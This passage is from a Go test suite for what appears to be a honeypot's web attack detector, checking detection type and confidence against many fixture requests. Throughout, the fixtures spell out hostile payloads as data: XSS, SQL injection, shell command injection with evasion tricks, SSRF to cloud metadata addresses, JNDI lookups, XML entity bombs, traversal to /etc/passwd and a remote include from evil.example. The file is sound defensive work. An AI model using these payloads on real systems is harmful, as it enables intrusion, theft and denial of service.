		{name: "slash-delimited XSS handler", input: detectionInput{Path: "/", RawQuery: `q=<svg/onload=alert(1)>`}, attackType: "XSS", confidence: confidenceHigh},
		{name: "SVG animated XSS handler", input: detectionInput{Path: "/", RawQuery: `q=<svg><set attributeName=onmouseover to=alert(1)>`}, attackType: "XSS", confidence: confidenceHigh},
		{name: "command and file overlap", input: detectionInput{Path: "/", RawQuery: `x=$(cut -d: -f1 /etc/passwd)`}, attackType: "Command Injection", confidence: confidenceHigh},
		{name: "TFTP SSRF overlap", input: detectionInput{Path: "/", RawQuery: `url=tftp://127.0.0.1/etc/passwd`}, attackType: "SSRF", confidence: confidenceMedium},
		{name: "traversal and file overlap", input: detectionInput{Path: "/", RawQuery: `file=../../etc/group`}, attackType: "LFI/RFI", confidence: confidenceHigh},
	}

	for _, test := range tests {
		t.Run(test.name, func(t *testing.T) {
			for _, found := range detectAttacks(test.input) {
				if found.AttackType != test.attackType {
					continue
				}
				if found.Confidence != test.confidence {
					t.Fatalf("confidence = %q, want %q", found.Confidence, test.confidence)
				}
				return
			}
			t.Fatalf("missing %q detection", test.attackType)
		})
	}
}

// Check encoding and syntax evasions
func TestDetectionCoversEncodedAndStructuredEvasions(t *testing.T) {
	encodedSQL := repeatedlyEscapeQuery("1 union select", 15)
	xmlBomb := `<!DOCTYPE lolz [` +
		`<!ENTITY a "0123456789">` +
		`<!ENTITY b "&a;&a;&a;&a;&a;&a;&a;&a;&a;&a;">` +
		`<!ENTITY c "&b;&b;&b;&b;&b;&b;&b;&b;&b;&b;">` +
		`<!ENTITY d "&c;&c;&c;&c;&c;&c;&c;&c;&c;&c;">]>`
	parameterEntityBomb := `<!DOCTYPE lolz [` +
		`<!ENTITY % a "0123456789">` +
		`<!ENTITY % b "%a;%a;%a;%a;%a;">` +
		`<!ENTITY % c "%b;%b;%b;%b;%b;">` +
		`<!ENTITY % d "%c;%c;%c;%c;%c;">]>`

	tests := []struct {
		name       string
		input      detectionInput
		attackType string
	}{
		{name: "deep percent encoding", input: detectionInput{Path: "/", RawQuery: "q=" + encodedSQL}, attackType: "SQL Injection"},
		{name: "bare numeric SQL operand", input: detectionInput{Path: "/", RawQuery: "id=1 OR 1"}, attackType: "SQL Injection"},
		{name: "quoted SQL operand", input: detectionInput{Path: "/", RawQuery: `id=' OR 'x'`}, attackType: "SQL Injection"},
		{name: "SQL between predicate", input: detectionInput{Path: "/", RawQuery: "id=1 OR 1 BETWEEN 0 AND 2"}, attackType: "SQL Injection"},
		{name: "SQL in predicate", input: detectionInput{Path: "/", RawQuery: "id=1 OR 1 IN (1,2)"}, attackType: "SQL Injection"},
		{name: "SQL null predicate", input: detectionInput{Path: "/", RawQuery: "id=1 OR 1 IS NOT NULL"}, attackType: "SQL Injection"},
		{name: "SQL exists predicate", input: detectionInput{Path: "/", RawQuery: "id=1 OR EXISTS(SELECT 1)"}, attackType: "SQL Injection"},
		{name: "nested SQL functions", input: detectionInput{Path: "/", RawQuery: "id=1 OR ASCII(SUBSTRING('a',1,1))=97"}, attackType: "SQL Injection"},
		{name: "remove separator", input: detectionInput{Path: "/", RawQuery: "q=;rm -rf /tmp/x"}, attackType: "Command Injection"},
		{name: "generic command assignment", input: detectionInput{Path: "/", RawQuery: "cmd=hostname"}, attackType: "Command Injection"},
		{name: "ANSI-C shell quote", input: detectionInput{Path: "/", RawQuery: `q=;$'\x77hoami'`}, attackType: "Command Injection"},
		{name: "arbitrary SSRF parameter", input: detectionInput{Path: "/", RawQuery: "x=http://127.0.0.1/"}, attackType: "SSRF"},
		{name: "plain SSRF body", input: detectionInput{Path: "/", Body: "http://127.0.0.1/", Header: http.Header{"Content-Type": []string{"text/plain"}}}, attackType: "SSRF"},
		{name: "SSRF referer", input: detectionInput{Path: "/", Header: http.Header{"Referer": []string{"http://127.0.0.1/"}}}, attackType: "SSRF"},
		{name: "repeated local separators", input: detectionInput{Path: "/", RawQuery: "file=/etc//passwd"}, attackType: "LFI/RFI"},
		{name: "dot local segment", input: detectionInput{Path: "/", RawQuery: "f=/etc/./passwd"}, attackType: "LFI/RFI"},
		{name: "generic remote include", input: detectionInput{Path: "/", RawQuery: "x=http://evil.example/shell.txt"}, attackType: "LFI/RFI"},
		{name: "bounded XML expansion", input: detectionInput{Path: "/", Body: xmlBomb, Header: http.Header{"Content-Type": []string{"application/xml"}}}, attackType: "XML Entity"},
		{name: "parameter entity expansion", input: detectionInput{Path: "/", Body: parameterEntityBomb, Header: http.Header{"Content-Type": []string{"application/xml"}}}, attackType: "XML Entity"},
		{name: "six-pass traversal", input: detectionInput{Path: "/", RawQuery: "p=%25252525252e%25252525252e%25252525252fetc%25252525252fpasswd"}, attackType: "Path Traversal"},
		{name: "NUL traversal", input: detectionInput{Path: "/", RawQuery: "p=..%00/..%00/etc/passwd"}, attackType: "Path Traversal"},
		{name: "Unicode traversal", input: detectionInput{Path: "/", RawQuery: "p=%E2%80%A4%E2%80%A4%E2%81%84etc/passwd"}, attackType: "Path Traversal"},
		{name: "NUL SQL", input: detectionInput{Path: "/", RawQuery: "id=1%00OR%001=1"}, attackType: "SQL Injection"},
		{name: "fullwidth SSRF address", input: detectionInput{Path: "/", RawQuery: "url=http://%EF%BC%91%EF%BC%92%EF%BC%97.0.0.1/"}, attackType: "SSRF"},
		{name: "parameterized IFS", input: detectionInput{Path: "/", RawQuery: `x=;whoami${IFS%??}`}, attackType: "Command Injection"},
		{name: "globbed command path", input: detectionInput{Path: "/", RawQuery: `x=;/???/whoami`}, attackType: "Command Injection"},
		{name: "globbed command name", input: detectionInput{Path: "/", RawQuery: `x=;c?t /etc/passwd`}, attackType: "Command Injection"},
		{name: "PATH-derived separator", input: detectionInput{Path: "/", RawQuery: `x=;${PATH:0:1}whoami`}, attackType: "Command Injection"},
		{name: "generic command substitution", input: detectionInput{Path: "/", RawQuery: `x=;$(printf whoami)`}, attackType: "Command Injection"},
		{name: "environment-prefixed command", input: detectionInput{Path: "/", RawQuery: `x=;FOO=bar whoami`}, attackType: "Command Injection"},
		{name: "escaped command name", input: detectionInput{Path: "/", RawQuery: `x=;wh\oami`}, attackType: "Command Injection"},
		{name: "comment after command", input: detectionInput{Path: "/", RawQuery: `x=;whoami#`}, attackType: "Command Injection"},
		{name: "single-quoted command", input: detectionInput{Path: "/", RawQuery: `x=;'whoami'`}, attackType: "Command Injection"},
		{name: "double-quoted command", input: detectionInput{Path: "/", RawQuery: `x=;"whoami"`}, attackType: "Command Injection"},
		{name: "variable suffix after command", input: detectionInput{Path: "/", RawQuery: `x=;whoami$`}, attackType: "Command Injection"},
		{name: "subshell command", input: detectionInput{Path: "/", RawQuery: `x=;(whoami)`}, attackType: "Command Injection"},
		{name: "grouped command", input: detectionInput{Path: "/", RawQuery: `x=;{whoami;}`}, attackType: "Command Injection"},
		{name: "conditional command", input: detectionInput{Path: "/", RawQuery: `x=;if true;then whoami;fi`}, attackType: "Command Injection"},
		{name: "looped command", input: detectionInput{Path: "/", RawQuery: `x=;while true;do whoami;done`}, attackType: "Command Injection"},
		{name: "evaluated command", input: detectionInput{Path: "/", RawQuery: `x=;eval whoami`}, attackType: "Command Injection"},
		{name: "JSON command substitution", input: detectionInput{Path: "/", Body: `{"value":"$(printf whoami)"}`, Header: http.Header{"Content-Type": []string{"application/json"}}}, attackType: "Command Injection"},
		{name: "compact quoted SQL OR", input: detectionInput{Path: "/", RawQuery: `u='or(1)=1`}, attackType: "SQL Injection"},
		{name: "parenthesized quoted SQL", input: detectionInput{Path: "/", RawQuery: `u='or('1')='1`}, attackType: "SQL Injection"},
		{name: "compact numeric SQL OR", input: detectionInput{Path: "/", RawQuery: `u=1or(1)=1`}, attackType: "SQL Injection"},
		{name: "compact SQL AND", input: detectionInput{Path: "/", RawQuery: `u='and(1)=(1)`}, attackType: "SQL Injection"},
		{name: "negated SQL operand", input: detectionInput{Path: "/", RawQuery: `u='or not(1)=2`}, attackType: "SQL Injection"},
		{name: "hexadecimal SQL operand", input: detectionInput{Path: "/", RawQuery: `u=1 or 'a'=0x61`}, attackType: "SQL Injection"},
		{name: "function SQL operands", input: detectionInput{Path: "/", RawQuery: `u=1 or char(49)=char(49)`}, attackType: "SQL Injection"},
		{name: "compact SQL CASE", input: detectionInput{Path: "/", RawQuery: `u=1 and case when 1=1 then 1 else 0 end`}, attackType: "SQL Injection"},
		{name: "compact SQL IF", input: detectionInput{Path: "/", RawQuery: `u=1 and if(1=1,1,0)`}, attackType: "SQL Injection"},
		{name: "compact SQL HAVING", input: detectionInput{Path: "/", RawQuery: `u=1 having 1=1`}, attackType: "SQL Injection"},
		{name: "compact SQL XOR", input: detectionInput{Path: "/", RawQuery: `u=1 xor(1)=1`}, attackType: "SQL Injection"},
		{name: "quoted SQL true", input: detectionInput{Path: "/", RawQuery: `u=' OR true--`}, attackType: "SQL Injection"},
		{name: "numeric SQL true", input: detectionInput{Path: "/", RawQuery: `u=1 OR true`}, attackType: "SQL Injection"},
		{name: "JSON numeric SQL OR", input: detectionInput{Path: "/", Body: `{"id":"1 or 1=1"}`, Header: http.Header{"Content-Type": []string{"application/json"}}}, attackType: "SQL Injection"},
		{name: "JSON numeric SQL AND", input: detectionInput{Path: "/", Body: `{"id":"1 and 1=1"}`, Header: http.Header{"Content-Type": []string{"application/json"}}}, attackType: "SQL Injection"},
		{name: "JSON parenthesized SQL", input: detectionInput{Path: "/", Body: `{"id":"1 or (1)=1"}`, Header: http.Header{"Content-Type": []string{"application/json"}}}, attackType: "SQL Injection"},
		{name: "nested environment JNDI", input: detectionInput{Path: "/", RawQuery: `q=${${env:X:-${lower:j}}}ndi:ldap://example.com/a}`}, attackType: "JNDI Injection"},
		{name: "nested system JNDI", input: detectionInput{Path: "/", RawQuery: `q=${${sys:j}ndi:ldap://example.com/a}`}, attackType: "JNDI Injection"},
		{name: "nested date JNDI", input: detectionInput{Path: "/", RawQuery: `q=${${date:j}ndi:ldap://example.com/a}`}, attackType: "JNDI Injection"},
		{name: "nested main JNDI", input: detectionInput{Path: "/", RawQuery: `q=${${main:j}ndi:ldap://example.com/a}`}, attackType: "JNDI Injection"},
		{name: "nested context JNDI", input: detectionInput{Path: "/", RawQuery: `q=${${ctx:j}ndi:ldap://example.com/a}`}, attackType: "JNDI Injection"},
		{name: "JSON XML entity", input: detectionInput{Path: "/", Body: `{"xml":"<!ENTITY x SYSTEM \"file:///etc/passwd\">"}`, Header: http.Header{"Content-Type": []string{"application/json"}}}, attackType: "XML Entity"},
		{name: "Bearer JNDI", input: detectionInput{Path: "/", Header: http.Header{"Authorization": []string{"Bearer ${jndi:ldap://example.com/a}"}}}, attackType: "JNDI Injection"},
		{name: "Bearer SQL", input: detectionInput{Path: "/", Header: http.Header{"Authorization": []string{"Bearer 1 OR 1=1"}}}, attackType: "SQL Injection"},
		{name: "XML content type", input: detectionInput{Path: "/", Header: http.Header{"Content-Type": []string{`<!ENTITY x SYSTEM "file:///etc/passwd">`}}}, attackType: "XML Entity"},
		{name: "JSON Schema operator", input: detectionInput{Path: "/", RawQuery: `user[$jsonSchema]=x`}, attackType: "NoSQL Injection"},
		{name: "link SSRF sink", input: detectionInput{Path: "/", RawQuery: "link=http://169.254.169.254/"}, attackType: "SSRF"},
		{name: "image URL SSRF sink", input: detectionInput{Path: "/", RawQuery: "imageurl=http://127.0.0.1/"}, attackType: "SSRF"},
		{name: "benchmark SSRF range", input: detectionInput{Path: "/", RawQuery: "url=http://198.18.0.1/"}, attackType: "SSRF"},
		{name: "JAR SSRF scheme", input: detectionInput{Path: "/", RawQuery: "url=jar:http://127.0.0.1/a.jar!/x"}, attackType: "SSRF"},
	}

	for _, test := range tests {
		t.Run(test.name, func(t *testing.T) {
			if detections := detectAttacks(test.input); !hasDetectionType(detections, test.attackType) {
				t.Fatalf("missing %q detection in %+v", test.attackType, detections)
			}
		})
	}
}

// Inspect UTF-16 and UTF-32 XML with BOM and heuristic byte order detection
func TestXMLDetectionHandlesUnicodeBodies(t *testing.T) {
	xmlEntity := `<!ENTITY x SYSTEM "file:///etc/passwd">`
	tests := []struct {
		name string
		body []byte
	}{
		{name: "UTF-16 little endian with BOM", body: encodeUTF16Fixture(xmlEntity, binary.LittleEndian, true)},
		{name: "UTF-16 big endian without BOM", body: encodeUTF16Fixture(xmlEntity, binary.BigEndian, false)},
		{name: "UTF-32 little endian with BOM", body: encodeUTF32Fixture(xmlEntity, binary.LittleEndian, true)},
		{name: "UTF-32 big endian with BOM", body: encodeUTF32Fixture(xmlEntity, binary.BigEndian, true)},
	}

	for _, test := range tests {
		t.Run(test.name, func(t *testing.T) {
			input := detectionInput{Path: "/", Body: string(test.body), Header: http.Header{"Content-Type": []string{"application/xml"}}}
			if detections := detectAttacks(input); !hasDetectionType(detections, "XML Entity") {
				t.Fatalf("missing XML detection in %+v", detections)
			}
		})
	}
}

// Keep prose signatures below the alerting threshold
func TestAmbiguousProseNeverReachesHighConfidence(t *testing.T) {
	tests := []struct {
		name       string
		body       string
		attackType string
	}{
		{name: "go prose", body: "please; go home", attackType: "Command Injection"},
		{name: "strings prose", body: "lists; strings are accepted", attackType: "Command Injection"},
		{name: "timeout prose", body: "retries; timeout is short", attackType: "Command Injection"},
		{name: "short command prose", body: "list; ls files", attackType: "Command Injection"},
		{name: "ampersand prose", body: "bread & id", attackType: "Command Injection"},
		{name: "stacked drop prose", body: "please stop by; drop by anytime", attackType: "SQL Injection"},
		{name: "stacked select prose", body: "pick one; select carefully", attackType: "SQL Injection"},
		{name: "sleep source example", body: "the fix is sleep(100) in the loop", attackType: "SQL Injection"},
		{name: "style documentation", body: "use a <style> tag", attackType: "XSS"},
		{name: "SVG documentation", body: "use an <svg> tag", attackType: "XSS"},
		{name: "MathML documentation", body: "use a <math> tag", attackType: "XSS"},
	}

	for _, test := range tests {
		t.Run(test.name, func(t *testing.T) {
			detections := detectAttacks(detectionInput{Path: "/guide", Body: test.body})
			for _, found := range detections {
				if found.AttackType == test.attackType {
					if found.Confidence != confidenceMedium {
						t.Fatalf("confidence = %q, want %q", found.Confidence, confidenceMedium)
					}
					return
				}
			}
		})
	}
}

// Normalize shell word escapes and balanced quotes
func TestCommandDetectionHandlesSplitWords(t *testing.T) {
	tests := []struct {
		name  string
		query string
		want  bool
	}{
		{name: "escaped command prefix", query: `cmd=\whoami`, want: true},
		{name: "encoded command prefix", query: `cmd=%5Cwhoami`, want: true},
		{name: "escaped generic assignment", query: `q=\whoami`, want: true},
		{name: "subshell builtin", query: `value=0%26%26%28%3A%29`, want: true},
		{name: "semicolon", query: `value=x%3B+w%22h%22oami`, want: true},
		{name: "strong separator", query: `value=x+%26%26+w%22h%22oami`, want: true},
		{name: "substitution", query: `value=%24%28w%22h%22oami%29`, want: true},
		{name: "unmatched quote", query: `value=x%3B+w%22hoami`, want: false},
		{name: "unmatched terminal quote", query: `value=x%3B+c%27u%27r%27l`, want: false},
		{name: "quoted whole word", query: `value=x%3B+say+%22whoami%22`, want: false},
	}

	for _, test := range tests {
		t.Run(test.name, func(t *testing.T) {
			found := hasDetectionType(detectAttacks(detectionInput{Path: "/", RawQuery: test.query}), "Command Injection")
			if found != test.want {
				t.Fatalf("command detection = %t, want %t", found, test.want)
			}
		})
	}
}

// Cover every ASCII control ignored inside URL schemes
func TestXSSDetectionHandlesIgnoredSchemeControls(t *testing.T) {
	queries := []string{
		"next=java%09script%3Aalert(1)",
		"next=java%0Ascript%3Aalert(1)",
		"next=java%0Dscript%3Aalert(1)",
	}
	for _, query := range queries {
		detections := detectAttacks(detectionInput{Path: "/", RawQuery: query})
		matched := false
		for _, found := range detections {
			if found.AttackType == "XSS" && found.Confidence == confidenceMedium {
				matched = true
				break
			}
		}
		if !matched {
			t.Fatalf("missing medium XSS detection in %+v", detections)
		}
	}
}

// Cover URL parsing and SSRF confidence
func TestSSRFDetectionHandlesSpecialURLForms(t *testing.T) {
	tests := []struct {
		name       string
		query      string
		confidence confidence
	}{
		{name: "triple slash", query: "url=http:///169.254.169.254/latest", confidence: confidenceHigh},
		{name: "backslash authority", query: `url=http:\\169.254.169.254/latest`, confidence: confidenceHigh},
		{name: "opaque HTTP form", query: "url=http:169.254.169.254/latest", confidence: confidenceHigh},
		{name: "fetch sink", query: "fetch=http://127.0.0.1/admin", confidence: confidenceHigh},
		{name: "webhook sink", query: "webhook=http://localhost/callback", confidence: confidenceHigh},
		{name: "host sink", query: "host=http://127.0.0.1/admin", confidence: confidenceMedium},
		{name: "source sink", query: "src=http://[::1]/asset", confidence: confidenceMedium},
		{name: "image sink", query: "image=http://localhost/pixel", confidence: confidenceMedium},
		{name: "decimal metadata IP", query: "url=http://2852039166/latest", confidence: confidenceHigh},
		{name: "dotted hexadecimal IP", query: "url=http://0xa9.0xfe.0xa9.0xfe/latest", confidence: confidenceHigh},
		{name: "dotted octal IP", query: "url=http://0251.0376.0251.0376/latest", confidence: confidenceHigh},
		{name: "hyphenated nip hostname", query: "url=http://169-254-169-254.nip.io/latest", confidence: confidenceHigh},
		{name: "userinfo target", query: "url=http://example.com@169.254.169.254/latest", confidence: confidenceHigh},
	}

	for _, test := range tests {
		t.Run(test.name, func(t *testing.T) {
			detections := detectAttacks(detectionInput{Path: "/", RawQuery: test.query})
			for _, found := range detections {
				if found.AttackType == "SSRF" {
					if found.Confidence != test.confidence {
						t.Fatalf("confidence = %q, want %q", found.Confidence, test.confidence)
					}
					return
				}
			}
			t.Fatalf("missing SSRF detection in %+v", detections)
		})
	}
}

// Keep public and relative targets out of SSRF detections
func TestSSRFDetectionRejectsSafeTargets(t *testing.T) {
	queries := []string{
		"next=/home",
		"fetch=https://example.com/release",
		"url=https://example.com/release",
		"host=http://8.8.8.8/status",
		"src=https://cdn.example.com/image.svg",
		"image=data:image/png;base64,AAAA",
	}
	for _, query := range queries {
		if detections := detectAttacks(detectionInput{Path: "/", RawQuery: query}); hasDetectionType(detections, "SSRF") {
			t.Fatalf("safe query %q produced SSRF in %+v", query, detections)
		}
	}
}

// Decode bounded structured Base64 values while preserving their field names
func TestDetectionDecodesStructuredBase64Values(t *testing.T) {
	standardXSS := base64.StdEncoding.EncodeToString([]byte(`<script>alert(1)</script>`))
	formCommand := base64.StdEncoding.EncodeToString([]byte("whoami"))
	jsonSSRF := base64.StdEncoding.EncodeToString([]byte("http://169.254.169.254/latest"))
	urlJNDI := base64.RawURLEncoding.EncodeToString([]byte(`🍯${jndi:ldap://example.com/a}`))
	recursiveCommand := "whoami"
	for range 3 {
		recursiveCommand = base64.StdEncoding.EncodeToString([]byte(recursiveCommand))
	}
	if !strings.ContainsAny(urlJNDI, "-_") {
		t.Fatal("URL safe fixture does not exercise its distinct alphabet")
	}
	tests := []struct {
		name       string
		input      detectionInput
		attackType string
	}{
		{name: "standard query value", input: detectionInput{Path: "/", RawQuery: "q=" + url.QueryEscape(standardXSS)}, attackType: "XSS"},
		{name: "form command value", input: detectionInput{Path: "/", Body: "cmd=" + url.QueryEscape(formCommand), Header: http.Header{"Content-Type": []string{"application/x-www-form-urlencoded"}}}, attackType: "Command Injection"},
		{name: "JSON URL value", input: detectionInput{Path: "/", Body: `{"url":"` + jsonSSRF + `"}`, Header: http.Header{"Content-Type": []string{"application/json"}}}, attackType: "SSRF"},
		{name: "raw URL safe value", input: detectionInput{Path: "/", RawQuery: "q=" + urlJNDI}, attackType: "JNDI Injection"},
		{name: "recursive command value", input: detectionInput{Path: "/", RawQuery: "cmd=" + recursiveCommand}, attackType: "Command Injection"},
	}

	for _, test := range tests {
		t.Run(test.name, func(t *testing.T) {
			if detections := detectAttacks(test.input); !hasDetectionType(detections, test.attackType) {
				t.Fatalf("missing %q detection in %+v", test.attackType, detections)
			}
		})
	}
}

// Bound Base64 work while rejecting binary tokens that resemble text encoding
func TestStructuredBase64DecodingStaysConservative(t *testing.T) {
	binary := base64.StdEncoding.EncodeToString([]byte{0, 1, 2, 3, 4, 5, 6, 7})
	input := detectionInput{Path: "/", RawQuery: "session=" + url.QueryEscape(binary)}
	if detections := detectAttacks(input); len(detections) != 0 {
		t.Fatalf("binary Base64 input produced detections: %+v", detections)
	}
	textBody := base64.StdEncoding.EncodeToString([]byte(`${jndi:ldap://example.com/a}`))
	if detections := detectAttacks(detectionInput{Path: "/", Body: textBody}); !hasDetectionType(detections, "JNDI Injection") {
		t.Fatalf("textual Base64 body was not inspected: %+v", detections)
	}
	tooLarge := base64.StdEncoding.EncodeToString([]byte(strings.Repeat("x", maxRequestBodySize+1)))
	if _, ok := decodeBase64Text(tooLarge); ok {
		t.Fatal("oversized Base64 value was decoded")
	}

	fields := make([]string, 20)
	for index := range fields {
		encoded := base64.RawURLEncoding.EncodeToString([]byte("ordinary value"))
		fields[index] = "q=" + encoded
	}
	fields[len(fields)-1] = "q=" + base64.RawURLEncoding.EncodeToString([]byte(`<script>alert(1)</script>`))
	if detections := detectAttacks(detectionInput{Path: "/", RawQuery: strings.Join(fields, "&")}); !hasDetectionType(detections, "XSS") {
		t.Fatalf("tail Base64 candidate was not inspected: %+v", detections)
	}
	fields[8] = "q=" + base64.RawURLEncoding.EncodeToString([]byte(`<script>alert(1)</script>`))
	if detections := detectAttacks(detectionInput{Path: "/", RawQuery: strings.Join(fields[:17], "&")}); !hasDetectionType(detections, "XSS") {
		t.Fatalf("middle Base64 candidate was not inspected: %+v", detections)
	}
}

// Keep data URI decoding restricted to executable media and XSS classification
func TestXSSDataURIDecodingStaysScoped(t *testing.T) {
	activeScript := base64.StdEncoding.EncodeToString([]byte(`<script>alert(1)</script>`))
	harmlessHTML := base64.StdEncoding.EncodeToString([]byte(`<p>Hello</p>`))
	shellText := base64.StdEncoding.EncodeToString([]byte(`;whoami`))
	tests := []struct {
		name       string
		query      string
		prohibited string
	}{
		{name: "plain text media", query: "q=data:text/plain;base64," + activeScript, prohibited: "XSS"},
		{name: "inert image media", query: "q=data:image/png;base64," + activeScript, prohibited: "XSS"},
		{name: "harmless active document", query: "q=data:text/html;base64," + harmlessHTML, prohibited: "XSS"},
		{name: "browser-only decoding", query: "q=data:text/html;base64," + shellText, prohibited: "Command Injection"},
	}
	for _, test := range tests {
		t.Run(test.name, func(t *testing.T) {
			if detections := detectAttacks(detectionInput{Path: "/", RawQuery: test.query}); hasDetectionType(detections, test.prohibited) {
				t.Fatalf("data URI produced prohibited %q detection: %+v", test.prohibited, detections)
			}
		})
	}
}

// Detect raw and Base64 text in multipart fields
func TestDetectionScansMultipartText(t *testing.T) {
	tests := []struct {
		name       string
		field      string
		value      string
		attackType string
	}{
		{name: "raw XSS", field: "q", value: `<script>alert(1)</script>`, attackType: "XSS"},
		{name: "Base64 SQL", field: "p", value: `dT0nIE9SIDE9MSAtLQ==`, attackType: "SQL Injection"},
		{name: "SSRF field", field: "url", value: "http://169.254.169.254/", attackType: "SSRF"},
		{name: "command field", field: "cmd", value: "whoami", attackType: "Command Injection"},
		{name: "NoSQL field", field: "user[$ne]", value: "guest", attackType: "NoSQL Injection"},
		{name: "empty NoSQL field", field: "user[$ne]", value: "", attackType: "NoSQL Injection"},
		{name: "remote include field", field: "file", value: "http://evil.example/shell.txt", attackType: "LFI/RFI"},
	}
	for _, test := range tests {
		t.Run(test.name, func(t *testing.T) {
			body := "--ghoney-boundary\r\n" +
				"Content-Disposition: form-data; name=\"" + test.field + "\"\r\n\r\n" +
				test.value + "\r\n" +
				"--ghoney-boundary--\r\n"
			input := detectionInput{
				Path:   "/",
				Body:   body,
				Header: http.Header{"Content-Type": []string{"multipart/form-data; boundary=ghoney-boundary"}},
			}
			if detections := detectAttacks(input); !hasDetectionType(detections, test.attackType) {
				t.Fatalf("multipart text was not inspected: %+v", detections)
			}
		})
	}
}

// Keep only the strongest confidence for each family
func TestDetectionPromotesFamilyConfidence(t *testing.T) {
	tests := []struct {
		name       string
		input      detectionInput
		attackType string
	}{
		{name: "SQL", input: detectionInput{Path: "/", RawQuery: "a=1+OR+1=1&b=1+UNION+SELECT+password+FROM+users"}, attackType: "SQL Injection"},
		{name: "XSS", input: detectionInput{Path: "/", RawQuery: "a=javascript%3Aalert(1)&b=%3Csvg+onload%3Dalert(1)%3E"}, attackType: "XSS"},
		{name: "command", input: detectionInput{Path: "/", RawQuery: "a=ok%3Bid&cmd=whoami"}, attackType: "Command Injection"},
		{name: "NoSQL", input: detectionInput{Path: "/", Body: `{"age":{"$gt":18},"$where":"true"}`}, attackType: "NoSQL Injection"},
		{name: "NoSQL across sources", input: detectionInput{Path: "/", RawQuery: "user.%24where=true", Body: `{"age":{"$gt":18}}`, Header: http.Header{"Content-Type": []string{"application/json"}}}, attackType: "NoSQL Injection"},
		{name: "SSRF", input: detectionInput{Path: "/", RawQuery: "host=http://127.0.0.1&fetch=http://169.254.169.254/latest"}, attackType: "SSRF"},
	}

	for _, test := range tests {
		t.Run(test.name, func(t *testing.T) {
			matches := 0
			for _, found := range detectAttacks(test.input) {
				if found.AttackType == test.attackType {
					matches++
					if found.Confidence != confidenceHigh {
						t.Fatalf("promoted confidence = %q, want %q", found.Confidence, confidenceHigh)
					}
				}
			}
			if matches != 1 {
				t.Fatalf("family event count = %d, want 1", matches)
			}
		})
	}
}

// Check that prose and application data stay below the alert threshold
func TestBenignDetectionCorpus(t *testing.T) {
	inputs := []detectionInput{
		{RawQuery: "cmd=deploy&command=save&exec=query&shell=profile"},
		{RawQuery: "q=information_schema"},
		{RawQuery: "q=data:text/html;base64;charset=utf-8,AAAA"},
		{Body: `{"id":{"$oid":"507f1f77bcf86cd799439011"}}`},
		{RawQuery: "url=http://192.0.0.9/"},
		{Path: "/docs", Body: "Use curl to download the release, then inspect the environment configuration."},
		{Path: "/", Header: http.Header{"User-Agent": []string{"Mozilla/5.0 command-line curl-compatible client"}}},
		{Path: "/", Header: http.Header{"Cookie": []string{"theme=dark; notes=research & env=prod"}}},
		{Path: "/guide", Body: "The $where operator is disabled and javascript URI schemes are discussed in chapter five."},
		{Path: "/api", Body: `{"filter":"$ne is documented here","exists":true,"roles":["admin","reader"]}`},
		{Path: "/search", RawQuery: "description=%24where+is+mentioned+in+the+manual"},
		{Path: "/welcome", RawQuery: "onboarding=complete&online=true"},
		{Path: "/guide", Body: "The unionselect helper combines two internal result sets."},
		{Path: "/", RawQuery: "q=the fix is sleep(100) in the loop"},
		{Path: "/", Body: string([]byte{0xff, 0x00}) + ";whoami"},
		{Path: "/guide", Body: `<div data-onbeforetoggle="documented">Example markup</div>`},
		{Path: "/api", RawQuery: "session=cmVsZWFzZS1pZGVudGlmaWVy"},
		{Path: "/", RawQuery: "next=release-notes&u=profile&url=http://0x/status"},
		{Path: "/", RawQuery: "language=node&tool=echo&file=environment.txt"},
		{Path: "/", Header: http.Header{"Authorization": []string{"Bearer ordinary-token"}}},
		{Path: "/", Header: http.Header{"Authorization": []string{"Basic dXNlcjpvcmRpbmFyeQ=="}}},
		{Path: "/api", Body: `{"description":"$or is documented here"}`},
		{Path: "/guide", Body: "Store settings in the .env file."},
		{Path: "/guide", Body: "Use $(name) as a placeholder in this document."},
		{Path: "/guide", Body: "The team is true while the release is stable."},
		{Path: "/", RawQuery: "id=version1or2"},
		{Path: "/", Body: `<body>hello world</body>`},
	}

	for index, input := range inputs {
		if detections := detectAttacks(input); len(detections) != 0 {
			t.Fatalf("benign corpus item %d produced detections: %+v", index, detections)
		}
	}
}

// Cover extraction and decoding across request fields
func TestDetectionCoversFieldVariants(t *testing.T) {
	encodedSQL := base64.StdEncoding.EncodeToString([]byte("1 union select"))
	activeDocument := "data:text/html;base64," + base64.StdEncoding.EncodeToString([]byte("<script>alert(1)</script>"))
	plusToken := base64.StdEncoding.EncodeToString([]byte(";;><script>alert(1)</script>"))
	if !strings.Contains(plusToken, "+") {
		t.Fatal("fixture does not exercise literal plus")
	}
	repeatedHeaders := make([]string, 65)
	for index := range repeatedHeaders {
		repeatedHeaders[index] = fmt.Sprintf("benign-%d", index)
	}
	repeatedHeaders[64] = `${jndi:ldap://127.0.0.1/a}`
	denseHeaders := make([]string, 3501)
	for index := range denseHeaders {
		denseHeaders[index] = "a"
	}
	denseHeaders[3500] = "1 union select"
	tests := []struct {
		name       string
		input      detectionInput
		attackType string
		confidence confidence
	}{
		{"binary text run", detectionInput{Body: "1 OR 1=1" + strings.Repeat("\x00", 40)}, "SQL Injection", confidenceMedium},
		{"invalid gzip prefix", detectionInput{Body: "\x1f\x8bq=;whoami"}, "Command Injection", confidenceHigh},
		{"binary upload with SQL field", multipartDetectionFixture(t, "a.bin", "1 union select"), "SQL Injection", confidenceHigh},
		{"original upload filename", multipartDetectionFixture(t, "../../etc/passwd", "safe"), "Path Traversal", confidenceHigh},
		{"long header middle", detectionInput{Header: http.Header{"User-Agent": {strings.Repeat("a", 1500) + " 1 union select " + strings.Repeat("b", 1500)}}}, "SQL Injection", confidenceHigh},
		{"repeated header tail", detectionInput{Header: http.Header{"User-Agent": repeatedHeaders}}, "JNDI Injection", confidenceHigh},
		{"dense repeated header tail", detectionInput{Header: http.Header{"X": denseHeaders}}, "SQL Injection", confidenceHigh},
		{"custom header", detectionInput{Header: http.Header{"X-Api-Key": {"/etc/passwd"}}}, "LFI/RFI", confidenceHigh},
		{"spaced short command", detectionInput{RawQuery: "q=ok; id"}, "Command Injection", confidenceMedium},
		{"spaced listing command", detectionInput{RawQuery: "q=ok; ls /tmp"}, "Command Injection", confidenceMedium},
		{"additional command", detectionInput{RawQuery: "q=ok; systemctl"}, "Command Injection", confidenceHigh},
		{"empty shell expansion", detectionInput{RawQuery: "q=ok;i$@d"}, "Command Injection", confidenceMedium},
		{"shell default", detectionInput{RawQuery: "q=ok;i${x:-}d"}, "Command Injection", confidenceMedium},
		{"SQL column probe", detectionInput{RawQuery: "id=1 ORDER BY 1,2--"}, "SQL Injection", confidenceMedium},
